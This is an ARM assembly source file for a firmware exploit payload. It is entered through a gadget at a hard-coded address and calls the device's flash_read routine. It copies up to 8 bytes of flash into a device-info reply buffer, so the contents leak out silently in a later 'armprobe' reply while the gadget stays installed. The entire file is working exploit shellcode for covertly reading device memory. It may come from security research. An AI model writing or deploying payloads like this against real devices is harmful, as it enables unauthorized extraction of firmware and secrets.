.syntax unified
.arm
.global _start

/* Flash read-back payload (v2). Entered via gadget 0x2F8A7 with r3 =
 * value pointer. The host appends {u32 flash_addr, u16 len}. Reads len
 * bytes (max 8) into 0x405E18, inside the 22-byte device-info reply
 * source, via flash_read(addr, dest, len) at 0xCCAD9. The bytes then
 * appear in the next armprobe reply at body offset 63. Silent; the
 * gadget stays installed.
 */
_start:
    push    {r4, r5, lr}
    add     r4, r3, #(hdr - _start)
    ldr     r0, [r4]                 /* flash address                  */
    ldrh    r2, [r4, #4]             /* length (host limits to 8)       */
    ldr     r1, =0x00405e18          /* destination: marker[8:16]      */
    ldr     r5, =0x000ccad9
    blx     r5                       /* flash_read(addr, dest, len)    */
    ldr     r4, =0x00405e14
    str     r0, [r4]                 /* marker[4:8] = return code      */
    pop     {r4, r5, pc}
    .ltorg
hdr:
    /* Host appends: u32 flash address, u16 length. */
